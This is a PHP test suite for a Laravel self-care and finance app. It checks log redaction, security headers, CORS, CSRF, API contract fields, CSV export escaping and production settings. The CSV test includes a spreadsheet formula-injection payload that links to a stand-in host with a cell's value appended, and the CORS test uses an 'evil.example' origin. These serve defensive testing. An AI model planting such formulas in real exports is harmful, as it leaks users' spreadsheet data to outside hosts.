<?php

use App\Domain\Identity\Models\User;
use App\Domain\Privacy\Csv;
use App\Domain\Shared\Crypto\DataCipher;
use App\Http\Support\Reauthenticate;
use App\Support\Logging\TapRedaction;
use App\Support\ProductionConfig;
use Illuminate\Support\Facades\DB;
use Illuminate\Support\Facades\Log;
use Illuminate\Support\Str;
use Symfony\Component\Yaml\Yaml;

/** US-145 (NFR-PRV-003), NFR-SEC-009, NFR-SEC-007, NFR-REL-007, contract checks. */
it('never writes member content to logs, even when requests fail', function () {
    $logFile = storage_path('logs/leak-test.log');
    @unlink($logFile);
    config(['logging.channels.leak' => ['driver' => 'single', 'path' => $logFile, 'level' => 'debug', 'tap' => [TapRedaction::class]]]);
    config(['logging.default' => 'leak']);
    Log::forgetChannel('leak');

    member();
    $marker = 'LEAKCHECK-'.Str::uuid7();
    $this->postJson('/api/v1/mood-checkins', ['mood' => 9, 'note' => $marker])->assertStatus(422);
    $this->postJson('/api/v1/gratitude-entries', ['items' => [$marker, 'b', 'c', 'd']])->assertStatus(422);
    $this->postJson('/api/v1/sleep-logs', ['bed_at' => 'x', 'wake_at' => 'y', 'quality' => 3, 'note' => $marker])->assertStatus(422);
    // Finance notes and amounts (Phase 10).
    $this->postJson('/api/v1/expenses', ['category_id' => $this->getJson('/api/v1/finance-categories?kind=expense')->json('data.0.id'), 'amount' => '1.005', 'note' => $marker])->assertStatus(422);
    $this->postJson('/api/v1/savings-goals', ['name' => $marker, 'target_amount' => '-1'])->assertStatus(422);
    // Force a database error carrying the marker as a bound value.
    $this->postJson('/api/v1/mood-checkins', ['mood' => 3, 'note' => str_repeat('n', 999)])->assertCreated();
    try {
        DB::table('mood_checkins')->insert(['id' => 'not-a-uuid', 'owner_id' => 'x', 'mood' => 3, 'note' => $marker, 'occurred_at' => now(), 'local_date' => now()]);
    } catch (Throwable $e) {
        report($e);
    }
    Log::info('context check', ['note' => $marker, 'nested' => ['body' => $marker]]);

    $log = (string) @file_get_contents($logFile);
    expect($log)->toContain('sql_state')->not->toContain($marker);
});

it('redacts on every log channel that writes somewhere (Phase 13)', function () {
    $untapped = collect(config('logging.channels'))
        ->reject(fn (array $c, string $name) => in_array($name, ['stack', 'null', 'emergency'], true))
        ->filter(fn (array $c) => ! in_array(TapRedaction::class, $c['tap'] ?? [], true))
        ->keys()->all();
    expect($untapped)->toBe([]);
});

it('keeps journal text and keys out of stack traces (Phase 13)', function () {
    $params = fn (string $class, string $method) => collect((new ReflectionMethod($class, $method))->getParameters())
        ->filter(fn (ReflectionParameter $p) => $p->getAttributes(SensitiveParameter::class) !== [])->map->getName()->values()->all();
    expect($params(DataCipher::class, 'encrypt'))->toBe(['plaintext'])
        ->and($params(DataCipher::class, 'fromConfig'))->toBe(['ring', 'appKey'])
        ->and($params(Reauthenticate::class, 'check'))->toBe(['password', 'code']);
});

it('returns the error envelope with request id and no internals', function () {
    member();
    $response = $this->deleteJson('/api/v1/water-entries/'.Str::uuid7());
    $response->assertStatus(404)->assertJsonStructure(['error' => ['code', 'message', 'request_id']]);
    expect($response->getContent())->not->toContain('Exception')->not->toContain('vendor/');
    expect($response->headers->get('X-Request-Id'))->toBe($response->json('error.request_id'));
});

it('sends security headers on API responses', function () {
    $response = $this->getJson('/api/v1/legal/current')->assertOk();
    expect($response->headers->get('X-Content-Type-Options'))->toBe('nosniff')
        ->and($response->headers->get('Content-Security-Policy'))->toContain("frame-ancestors 'none'")
        ->and($response->headers->get('Referrer-Policy'))->toBe('strict-origin-when-cross-origin')
        ->and($response->headers->get('Cache-Control'))->toContain('no-store');
});

it('allows only configured native origins for CORS', function () {
    expect(config('cors.allowed_origins'))->not->toContain('*'); // default comes from CORS_ALLOWED_ORIGINS, never a wildcard
    config(['cors.allowed_origins' => explode(',', 'capacitor://localhost,https://localhost')]);
    $ok = $this->withHeaders(['Origin' => 'capacitor://localhost', 'Access-Control-Request-Method' => 'GET'])->options('/api/v1/legal/current');
    $bad = $this->withHeaders(['Origin' => 'https://evil.example', 'Access-Control-Request-Method' => 'GET'])->options('/api/v1/legal/current');
    expect($ok->headers->get('Access-Control-Allow-Origin'))->toBe('capacitor://localhost')
        ->and($bad->headers->get('Access-Control-Allow-Origin'))->toBeNull();
});

it('rejects cookie-authenticated writes without a CSRF token (NFR-SEC-007)', function () {
    $user = User::factory()->create();
    config(['session.driver' => 'hashed-database']);
    $login = $this->withHeaders(spa())->postJson('/api/v1/auth/login', ['email' => $user->email, 'password' => 'correct-horse-battery'])->assertOk();
    carrySession($login);

    // Laravel skips CSRF verification while APP_ENV=testing; switch it off for this one request.
    $this->app['env'] = 'local';
    expectError($this->withHeaders(spa())->postJson('/api/v1/water-entries', ['amount_ml' => 250]), 419, 'csrf_token_mismatch');
    $this->app['env'] = 'testing';
    expect(DB::table('water_entries')->count())->toBe(0);
});

describe('contract (docs/api/openapi.yaml)', function () {
    function schemaFor(string $name): array
    {
        $spec = Yaml::parseFile('/docs/api/openapi.yaml');
        $schema = $spec['components']['schemas'][$name];
        // allOf (JournalEntry = JournalEntrySummary + text): merge required fields and properties.
        foreach ($schema['allOf'] ?? [] as $part) {
            $part = isset($part['$ref']) ? schemaFor(basename($part['$ref'])) : $part;
            $schema['required'] = [...($schema['required'] ?? []), ...($part['required'] ?? [])];
            $schema['properties'] = [...($schema['properties'] ?? []), ...($part['properties'] ?? [])];
        }

        return $schema;
    }

    /**
     * Required keys are present, and a field may be null only if the contract allows null.
     * (A create response once returned "version": null and the web app rejected it.)
     *
     * @return list<string> problems
     */
    function contractProblems(string $schema, array $data): array
    {
        $spec = schemaFor($schema);
        $problems = [];
        foreach ($spec['required'] as $field) {
            if (! array_key_exists($field, $data)) {
                $problems[] = "{$schema}.{$field} missing";

                continue;
            }
            $prop = $spec['properties'][$field] ?? [];
            $types = (array) ($prop['type'] ?? []);
            $nullable = in_array('null', $types, true) || isset($prop['oneOf']);
            if ($data[$field] === null && ! $nullable) {
                $problems[] = "{$schema}.{$field} is null";
            }
        }

        return $problems;
    }

    it('documents every API route (Phase 13)', function () {
        $paths = Yaml::parseFile('/docs/api/openapi.yaml')['paths'];
        $missing = [];
        $checked = 0;
        foreach (app('router')->getRoutes() as $route) {
            $uri = $route->uri();
            if (! str_starts_with($uri, 'api/v1/')) {
                continue;
            }
            // Growth routes share one controller and are documented per kind.
            $uris = str_starts_with($uri, 'api/v1/{kind}') ? array_map(fn ($k) => str_replace('{kind}', $k, $uri), ['skills', 'courses', 'library-items']) : [$uri];
            foreach ($uris as $u) {
                foreach (array_diff($route->methods(), ['HEAD']) as $method) {
                    $checked++;
                    if (! isset($paths['/'.$u][strtolower($method)])) {
                        $missing[] = "{$method} /{$u}";
                    }
                }
            }
        }

        expect($checked)->toBeGreaterThan(150)
            ->and($missing)->toBe([]);
    });

    it('returns every required Me field', function () {
        member();
        $data = $this->getJson('/api/v1/me')->json('data');
        expect(contractProblems('Me', $data))->toBe([]);
    });

    it('returns every required field for self-care records', function () {
        member();
        $mood = $this->postJson('/api/v1/mood-checkins', ['mood' => 3, 'tags' => [['code' => 'calm']]])->json('data');
        $records = [
            'WaterEntry' => $this->postJson('/api/v1/water-entries', ['amount_ml' => 250])->json('data'),
            'SleepLog' => $this->postJson('/api/v1/sleep-logs', ['bed_at' => now()->subHours(9)->toIso8601String(), 'wake_at' => now()->subHour()->toIso8601String(), 'quality' => 3])->json('data'),
            'MoodCheckin' => $mood,
            'CareRoutine' => $this->postJson('/api/v1/care-routines', ['name' => 'AM', 'time_of_day' => 'morning', 'weekdays' => [1], 'steps' => ['Wash']])->json('data'),
            'FocusSession' => $this->postJson('/api/v1/focus-sessions', ['planned_minutes' => 25])->json('data'),
            'Habit' => $this->postJson('/api/v1/habits', ['name' => 'Read', 'completion_type' => 'check', 'schedule' => ['type' => 'daily']])->json('data'),
            'Meal' => $this->postJson('/api/v1/meals', ['meal_type' => 'snack', 'eaten_at' => now()->subHour()->toIso8601String(), 'description' => 'Apple'])->json('data'),
            'Activity' => $this->postJson('/api/v1/activities', ['type_code' => 'walk', 'started_at' => now()->subHour()->toIso8601String(), 'duration_minutes' => 30, 'intensity' => 'low'])->json('data'),
            'GratitudeEntry' => $this->postJson('/api/v1/gratitude-entries', ['items' => ['Tea'], 'mood_checkin_id' => $mood['id']])->json('data'),
            'Task' => $this->postJson('/api/v1/tasks', ['title' => 'Call', 'due_date' => now()->addDay()->toDateString(), 'due_time' => '10:00', 'reminder' => true, 'recurrence' => 'weekly'])->json('data'),
            'Goal' => $this->postJson('/api/v1/goals', ['title' => 'Run', 'progress_method' => 'milestones', 'milestones' => ['3 km']])->json('data'),
            'RoutineBlock' => $this->postJson('/api/v1/routine-blocks', ['name' => 'Work', 'start_time' => '09:00', 'end_time' => '12:00', 'weekdays' => [1, 2]])->json('data'),
            'Event' => $this->postJson('/api/v1/events', ['title' => 'Yoga', 'starts_at' => now()->addDay()->toIso8601String(), 'ends_at' => now()->addDay()->addHour()->toIso8601String(), 'recurrence' => 'weekly'])->json('data'),
            'PlannerDay' => $this->getJson('/api/v1/planner/day')->json('data'),
            'CalendarRange' => $this->getJson('/api/v1/calendar?from='.now()->toDateString().'&to='.now()->addDays(7)->toDateString())->json('data'),
        ];
        foreach ($records as $schema => $data) {
            expect(contractProblems($schema, $data))->toBe([]);
        }
    });

    it('returns every required field for journal, notes and growth records (Phase 09)', function () {
        member();
        $mood = $this->postJson('/api/v1/mood-checkins', ['mood' => 4])->json('data');
        $entry = $this->postJson('/api/v1/journal-entries', ['entry_type' => 'free', 'body' => 'Text', 'tags' => ['a'], 'mood_checkin_id' => $mood['id']])->json('data');
        $skill = $this->postJson('/api/v1/skills', ['name' => 'Spanish', 'current_level' => 2, 'target_level' => 4])->json('data');
        $records = [
            'JournalEntry' => $entry,
            'JournalEntrySummary' => $this->getJson('/api/v1/journal-entries')->json('data.0'),
            'JournalDraft' => $this->putJson('/api/v1/journal-drafts/new', ['entry_type' => 'free', 'entry_date' => now()->toDateString(), 'body' => 'Half'])->json('data'),
            'ReflectionTemplate' => $this->postJson('/api/v1/reflection-templates', ['name' => 'Week', 'questions' => ['Q']])->json('data'),
            'Note' => $this->postJson('/api/v1/notes', ['body' => 'N'])->json('data'),
            'NoteSummary' => $this->getJson('/api/v1/notes')->json('data.0'),
            'Skill' => $skill,
            'Course' => $this->postJson('/api/v1/courses', ['title' => 'Art', 'status' => 'planned', 'progress_mode' => 'lessons', 'lessons_done' => 0, 'lessons_total' => 8])->json('data'),
            'LibraryItem' => $this->postJson('/api/v1/library-items', ['title' => 'Book', 'item_type' => 'book', 'status' => 'want', 'progress_mode' => 'percent', 'progress_percent' => 0])->json('data'),
            'LearningSession' => $this->postJson('/api/v1/learning-sessions', ['skill_id' => $skill['id'], 'local_date' => now()->toDateString(), 'duration_minutes' => 20])->json('data'),
        ];
        foreach ($records as $schema => $data) {
            expect($data)->toBeArray()->and(contractProblems($schema, $data))->toBe([]);
        }
        // Lists repeat the same shape as single records.
        expect(contractProblems('Skill', $this->getJson('/api/v1/skills')->json('data.0')))->toBe([]);
    });

    it('returns every required field for finance records (Phase 10)', function () {
        member(['currency' => 'USD']);
        $category = $this->getJson('/api/v1/finance-categories?kind=expense')->json('data.0');
        $this->postJson('/api/v1/expenses', ['category_id' => $category['id'], 'amount' => '12.50', 'note' => 'Lunch'])->assertCreated();
        $this->putJson('/api/v1/budgets', ['category_id' => null, 'amount' => '300'])->assertOk();
        $goal = $this->postJson('/api/v1/savings-goals', ['name' => 'Trip', 'target_amount' => '500'])->json('data');
        $records = [
            'FinanceCategory' => $category,
            'MoneyRecord' => $this->getJson('/api/v1/expenses')->json('data.0'),
            'BudgetStatus' => $this->getJson('/api/v1/budgets')->json('data.0'),
            'FinanceSummary' => $this->getJson('/api/v1/finance/summary')->json('data'),
            'SavingsGoal' => $this->postJson("/api/v1/savings-goals/{$goal['id']}/contributions", ['amount' => '5'])->json('data'),
        ];
        foreach ($records as $schema => $data) {
            expect($data)->toBeArray()->and(contractProblems($schema, $data))->toBe([]);
        }
        expect(contractProblems('SavingsGoal', $this->getJson('/api/v1/savings-goals')->json('data.0')))->toBe([])
            ->and(contractProblems('Me', $this->getJson('/api/v1/me')->json('data')))->toBe([]);
    });

    it('returns every required field for preferences, quiet hours and reports (Phase 11)', function () {
        member(['currency' => 'USD']);
        $category = $this->getJson('/api/v1/finance-categories?kind=expense')->json('data.0');
        $this->postJson('/api/v1/expenses', ['category_id' => $category['id'], 'amount' => '12.50'])->assertCreated();
        $this->postJson('/api/v1/mood-checkins', ['mood' => 4])->assertCreated();
        foreach ($this->getJson('/api/v1/me/notification-preferences')->json('data') as $row) {
            expect(contractProblems('NotificationPreference', $row))->toBe([]);
        }
        $this->putJson('/api/v1/me/quiet-hours', ['start' => '22:00', 'end' => '07:00', 'version' => 0])->assertOk();
        expect(contractProblems('QuietHours', $this->getJson('/api/v1/me/quiet-hours')->json('data')))->toBe([])
            ->and(contractProblems('PeriodReport', $this->getJson('/api/v1/reports/weekly')->json('data')))->toBe([])
            ->and(contractProblems('PeriodReport', $this->getJson('/api/v1/reports/monthly')->json('data')))->toBe([]);
    });

    it('returns every required TodaySummary field', function () {
        member();
        $data = $this->getJson('/api/v1/dashboard/today')->json('data');
        expect(contractProblems('TodaySummary', $data))->toBe([]);
    });
});

it('neutralises spreadsheet formulas in every export CSV, but keeps negative numbers (Phase 13)', function () {
    $csv = Csv::write([
        ['title' => '=HYPERLINK("http://x/?"&B2,"click")', 'n' => '-12.50', 'note' => '@SUM(1)', 'plain' => 'ok'],
    ]);
    expect($csv)->toContain("'=HYPERLINK")->toContain(',-12.50,')->toContain("'@SUM(1)")->toContain(',ok');
});

it('lists unsafe production settings and passes a safe set (Phase 13)', function () {
    config(['app.debug' => true, 'mail.default' => 'log', 'session.secure' => null, 'sanctum.stateful' => ['localhost:5173'], 'app.url' => 'http://lifeos.test',
        'cache.default' => 'failover', 'cache.stores.failover.stores' => ['database', 'array'], 'queue.default' => 'sync',
        'filesystems.disks.files.driver' => 'local', 'filesystems.disks.exports.driver' => 'local', 'lifeos.data_keys' => '']);
    expect(ProductionConfig::problems())->toHaveCount(10);
    config(['cache.default' => 'file']);
    expect(ProductionConfig::problems())->toContain('CACHE_STORE must be shared (failover with redis,database); rate limits would not hold across containers.');

    config(['app.debug' => false, 'mail.default' => 'smtp', 'session.secure' => true, 'sanctum.stateful' => ['app.lifeos.example'], 'app.url' => 'https://app.lifeos.example',
        'cache.default' => 'failover', 'cache.stores.failover.stores' => ['redis', 'database'], 'queue.default' => 'failover',
        'filesystems.disks.files.driver' => 's3', 'filesystems.disks.exports.driver' => 's3', 'lifeos.data_keys' => 'k1:'.base64_encode(random_bytes(32))]);
    expect(ProductionConfig::problems())->toBe([]);
});
